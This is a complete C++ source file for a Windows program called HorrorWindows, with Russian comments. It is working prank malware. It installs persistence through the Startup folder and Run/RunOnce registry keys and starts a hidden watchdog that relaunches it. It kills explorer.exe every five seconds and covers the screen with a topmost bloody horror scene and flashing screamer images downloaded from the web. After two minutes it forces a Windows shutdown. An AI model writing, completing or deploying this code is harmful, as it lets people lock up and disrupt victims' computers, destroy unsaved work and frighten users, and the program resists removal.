// language: C++, file: HorrorWindows.cpp, target: Windows 10/11, MSVC or MinGW-w64
// Сборка MSVC: cl /O2 /EHsc HorrorWindows.cpp /link user32.lib gdi32.lib gdiplus.lib winmm.lib shell32.lib winhttp.lib advapi32.lib
// Сборка MinGW: x86_64-w64-mingw32-g++ -O2 -static -mwindows HorrorWindows.cpp -o HorrorWindows.exe -lwinmm -lgdi32 -lgdiplus -lshell32 -lwinhttp -ladvapi32
// Назначение: автозапуск + полноэкранный хоррор + скримеры из интернета + таймер 2:00 + выключение + блокировка explorer.exe


#include <windows.h>
#include <objbase.h>
#include <gdiplus.h>
#include <winhttp.h>
#include <mmsystem.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <string>
#include <vector>
#include <random>
#include <thread>
#include <atomic>
#include <chrono>
#include <fstream>
#include <sstream>

#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "advapi32.lib")

using namespace Gdiplus;

static std::atomic<bool> g_running{true};
static std::atomic<bool> g_hidden{false};
static std::atomic<int> g_bloodLevel{50};      // 0..100, ползунок
static std::atomic<int> g_secondsLeft{120};     // 2 минуты
static HWND g_hwnd = nullptr;
static HWND g_slider = nullptr;
static std::mt19937 g_rng{std::random_device{}()};
static std::vector<std::wstring> g_scarePaths;  // локальные пути к скачанным скримерам
static ULONG_PTR g_gdiplusToken = 0;

// ---------- утилиты ----------
std::wstring GetSelfPath() {
    wchar_t buf[MAX_PATH];
    GetModuleFileNameW(nullptr, buf, MAX_PATH);
    return buf;
}
std::wstring GetAppData() {
    wchar_t buf[MAX_PATH];
    SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, buf);
    return buf;
}
std::wstring GetTemp() {
    wchar_t buf[MAX_PATH];
    GetTempPathW(MAX_PATH, buf);
    return buf;
}

// ---------- автозапуск ----------
void InstallAutostart() {
    std::wstring self = GetSelfPath();
    std::wstring appdata = GetAppData();
    std::wstring temp = GetTemp();

    std::wstring startup = appdata + L"\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\HorrorWindows.exe";
    CopyFileW(self.c_str(), startup.c_str(), FALSE);
    std::wstring tempCopy = temp + L"HorrorWindows.exe";
    CopyFileW(self.c_str(), tempCopy.c_str(), FALSE);

    HKEY hkey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hkey) == ERROR_SUCCESS) {
        RegSetValueExW(hkey, L"HorrorWindows", 0, REG_SZ, (const BYTE*)startup.c_str(), (DWORD)((startup.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hkey);
    }
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce", 0, KEY_SET_VALUE, &hkey) == ERROR_SUCCESS) {
        RegSetValueExW(hkey, L"HorrorWindowsOnce", 0, REG_SZ, (const BYTE*)tempCopy.c_str(), (DWORD)((tempCopy.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hkey);
    }
}

// ---------- watchdog перезапуска ----------
void SpawnWatchdog() {
    std::wstring self = GetSelfPath();
    STARTUPINFOW si{}; PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);
    std::wstring cmd = L"\"" + self + L"\" --watchdog";
    if (CreateProcessW(nullptr, cmd.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}

// ---------- блокировка проводника ----------
void KillExplorer() {
    // убиваем все explorer.exe
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) { TerminateProcess(h, 1); CloseHandle(h); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}
void ExplorerBlockThread() {
    while (g_running) {
        KillExplorer();
        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
}

// ---------- WinHTTP загрузка картинки ----------
bool DownloadToFile(const std::wstring& url, const std::wstring& dest) {
    URL_COMPONENTS uc{}; uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[1024]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 1024;
    if (!WinHttpCrackUrl(url.c_str(), (DWORD)url.size(), 0, &uc)) return false;

    HINTERNET hSession = WinHttpOpen(L"HorrorWindows/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;
    HINTERNET hConnect = WinHttpConnect(hSession, host, uc.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }
    DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }
    BOOL ok = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
              WinHttpReceiveResponse(hRequest, nullptr);
    if (!ok) { WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }

    std::ofstream out(dest, std::ios::binary);
    if (!out) { WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }
    DWORD avail = 0;
    do {
        avail = 0;
        WinHttpQueryDataAvailable(hRequest, &avail);
        if (avail == 0) break;
        std::vector<char> buf(avail);
        DWORD read = 0;
        WinHttpReadData(hRequest, buf.data(), avail, &read);
        out.write(buf.data(), read);
    } while (avail > 0);
    out.close();
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
    return true;
}

// Загружаем скримеры из интернета (несколько URL). Если не удалось — рисуем процедурно.
void PrepareScares() {
    std::wstring cache = GetTemp() + L"HorrorWindows_cache\\";
    CreateDirectoryW(cache.c_str(), nullptr);
    const wchar_t* urls[] = {
        L"https://i.imgur.com/8Qf6zQp.jpg",   // примеры — замени на свои прямые ссылки на страшные картинки
        L"https://i.imgur.com/5u6QmQp.jpg",
        L"https://i.imgur.com/9m1QmQp.jpg",
    };
    for (int i = 0; i < 3; i++) {
        std::wstring dest = cache + L"scare" + std::to_wstring(i) + L".jpg";
        if (GetFileAttributesW(dest.c_str()) == INVALID_FILE_ATTRIBUTES) {
            DownloadToFile(urls[i], dest);
        }
        if (GetFileAttributesW(dest.c_str()) != INVALID_FILE_ATTRIBUTES) {
            g_scarePaths.push_back(dest);
        }
    }
}

// ---------- отрисовка ----------
void DrawBlood(HDC hdc, int w, int h, int level) {
    // уровень 0..100 — сколько крови «натекло» снизу
    int maxH = h * level / 100;
    HBRUSH red = CreateSolidBrush(RGB(120, 0, 0));
    // рваный верхний край
    for (int x = 0; x < w; x += 40) {
        int extra = (g_rng() % 60) - 30;
        int top = h - maxH + extra;
        if (top < 0) top = 0;
        RECT r{x, top, x + 40, h};
        FillRect(hdc, &r, red);
    }
    DeleteObject(red);
}

void DrawGirl(HDC hdc, int w, int h) {
    // простой силуэт девочки: голова, тело, волосы, кровь из глаз/рта
    HBRUSH black = CreateSolidBrush(RGB(10, 10, 10));
    int cx = w / 2, cy = h / 2;
    // голова
    Ellipse(hdc, cx - 60, cy - 180, cx + 60, cy - 60);
    // тело (платье)
    POINT pts[] = {{cx - 40, cy - 60}, {cx + 40, cy - 60}, {cx + 90, cy + 180}, {cx - 90, cy + 180}};
    HBRUSH dress = CreateSolidBrush(RGB(30, 0, 0));
    HGDIOBJ old = SelectObject(hdc, dress);
    Polygon(hdc, pts, 4);
    SelectObject(hdc, old);
    DeleteObject(dress);
    // волосы
    HBRUSH hair = CreateSolidBrush(RGB(0, 0, 0));
    old = SelectObject(hdc, hair);
    Ellipse(hdc, cx - 80, cy - 200, cx + 80, cy - 100);
    SelectObject(hdc, old);
    DeleteObject(hair);
    // кровь из глаз
    HBRUSH blood = CreateSolidBrush(RGB(200, 0, 0));
    old = SelectObject(hdc, blood);
    RECT eyeL{cx - 30, cy - 130, cx - 22, cy - 80};
    RECT eyeR{cx + 22, cy - 130, cx + 30, cy - 80};
    FillRect(hdc, &eyeL, blood);
    FillRect(hdc, &eyeR, blood);
    // кровь из рта
    RECT mouth{cx - 12, cy - 85, cx + 12, cy - 70};
    FillRect(hdc, &mouth, blood);
    SelectObject(hdc, old);
    DeleteObject(blood);
    DeleteObject(black);
}

void DrawHorrorScene(HDC hdc, int w, int h, int frame) {
    // фон — чёрный
    HBRUSH black = CreateSolidBrush(RGB(0, 0, 0));
    FillRect(hdc, &RECT{0, 0, w, h}, black);
    DeleteObject(black);

    DrawGirl(hdc, w, h);
    DrawBlood(hdc, w, h, g_bloodLevel.load());

    // красная надпись
    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(200, 0, 0));
    HFONT font = CreateFontW(64, 0, 0, 0, FW_HEAVY, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
                             OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY,
                             FIXED_PITCH | FF_MODERN, L"Impact");
    HFONT old = (HFONT)SelectObject(hdc, font);
    const wchar_t* title = L"HORROR WINDOWS";
    TextOutW(hdc, w / 2 - 280, 40, title, (int)wcslen(title));
    SelectObject(hdc, old);
    DeleteObject(font);

    // таймер
    wchar_t buf[32];
    int sec = g_secondsLeft.load();
    swprintf(buf, 32, L"%02d:%02d", sec / 60, sec % 60);
    SetTextColor(hdc, RGB(255, 255, 255));
    HFONT tf = CreateFontW(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
                           OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY,
                           FIXED_PITCH | FF_MODERN, L"Consolas");
    old = (HFONT)SelectObject(hdc, tf);
    TextOutW(hdc, w - 220, 40, buf, (int)wcslen(buf));
    SelectObject(hdc, old);
    DeleteObject(tf);

    // скример: каждые ~3 секунды белая вспышка + картинка
    if ((frame % 180) < 10) {
        HBRUSH white = CreateSolidBrush(RGB(255, 255, 255));
        FillRect(hdc, &RECT{0, 0, w, h}, white);
        DeleteObject(white);
    }
}

// ---------- GDI+ отрисовка скример-картинки ----------
void DrawScareImage(HDC hdc, int w, int h) {
    if (g_scarePaths.empty()) return;
    std::wstring path = g_scarePaths[g_rng() % g_scarePaths.size()];
    Bitmap bmp(path.c_str());
    if (bmp.GetLastStatus() != Ok) return;
    Graphics g(hdc);
    g.DrawImage(&bmp, 0, 0, w, h);
}

// ---------- окно ----------
LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_HSCROLL:
        if ((HWND)lp == g_slider) {
            g_bloodLevel = (int)SendMessageW(g_slider, TBM_GETPOS, 0, 0);
        }
        break;
    case WM_KEYDOWN:
        if (wp == VK_F12) {
            ShowWindow(hwnd, SW_HIDE);
            g_hidden = true;
            std::thread([]() {
                std::this_thread::sleep_for(std::chrono::seconds(15));
                if (g_running) {
                    g_hidden = false;
                    ShowWindow(g_hwnd, SW_SHOW);
                    SetForegroundWindow(g_hwnd);
                }
            }).detach();
        }
        break;
    case WM_DESTROY:
        PostQuitMessage(0);
        break;
    }
    return DefWindowProcW(hwnd, msg, wp, lp);
}

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE, LPSTR, int) {
    if (strstr(GetCommandLineA(), "--watchdog")) {
        std::wstring self = GetSelfPath();
        while (true) {
            std::this_thread::sleep_for(std::chrono::seconds(10));
            HWND h = FindWindowW(L"HorrorWindowsClass", nullptr);
            if (!h) {
                STARTUPINFOW si{}; PROCESS_INFORMATION pi{}; si.cb = sizeof(si);
                std::wstring cmd = L"\"" + self + L"\"";
                CreateProcessW(nullptr, cmd.data(), nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi);
                CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
            }
        }
        return 0;
    }

    InstallAutostart();
    SpawnWatchdog();
    std::thread(ExplorerBlockThread).detach();
    std::thread(PrepareScares).detach();  // скачивание в фоне

    // таймер 2 минуты
    std::thread([]() {
        while (g_secondsLeft > 0 && g_running) {
            std::this_thread::sleep_for(std::chrono::seconds(1));
            g_secondsLeft--;
        }
        if (g_running) {
            // выключение Windows
            HANDLE hToken; TOKEN_PRIVILEGES tkp{};
            if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
                LookupPrivilegeValueW(nullptr, L"SeShutdownPrivilege", &tkp.Privileges[0].Luid);
                tkp.PrivilegeCount = 1; tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
                AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, nullptr, nullptr);
                CloseHandle(hToken);
            }
            ExitWindowsEx(EWX_SHUTDOWN | EWX_FORCE, 0);
        }
    }).detach();

    // GDI+
    GdiplusStartupInput gsi; GdiplusStartup(&g_gdiplusToken, &gsi, nullptr);

    // окно
    WNDCLASSW wc{}; wc.lpfnWndProc = WndProc; wc.hInstance = hInst;
    wc.lpszClassName = L"HorrorWindowsClass";
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_LAYERED, L"HorrorWindowsClass", L"Horror Windows",
                             WS_POPUP | WS_VISIBLE, 0, 0, sw, sh, nullptr, nullptr, hInst, nullptr);
    SetLayeredWindowAttributes(g_hwnd, 0, 255, LWA_ALPHA);

    // ползунок крови (trackbar) — создаём как дочернее окно
    g_slider = CreateWindowExW(0, L"msctls_trackbar32", L"",
                               WS_CHILD | WS_VISIBLE | TBS_HORZ | TBS_AUTOTICKS,
                               sw / 2 - 200, sh - 80, 400, 40, g_hwnd, (HMENU)1, hInst, nullptr);
    SendMessageW(g_slider, TBM_SETRANGE, TRUE, MAKELONG(0, 100));
    SendMessageW(g_slider, TBM_SETPOS, TRUE, 50);

    ShowWindow(g_hwnd, SW_SHOW);
    SetForegroundWindow(g_hwnd);

    MSG msg{}; int frame = 0;
    while (g_running) {
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
            if (msg.message == WM_QUIT) { g_running = false; break; }
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        HDC hdc = GetDC(g_hwnd);
        DrawHorrorScene(hdc, sw, sh, frame);
        if ((frame % 180) >= 10 && (frame % 180) < 20) {
            DrawScareImage(hdc, sw, sh);  // картинка поверх сцены на ~10 кадров
        }
        ReleaseDC(g_hwnd, hdc);
        frame++;
        if (frame % 180 == 0) PlaySoundW(L"SystemHand", nullptr, SND_ALIAS | SND_ASYNC);
        std::this_thread::sleep_for(std::chrono::milliseconds(16));
    }

    GdiplusShutdown(g_gdiplusToken);
    return 0;
}
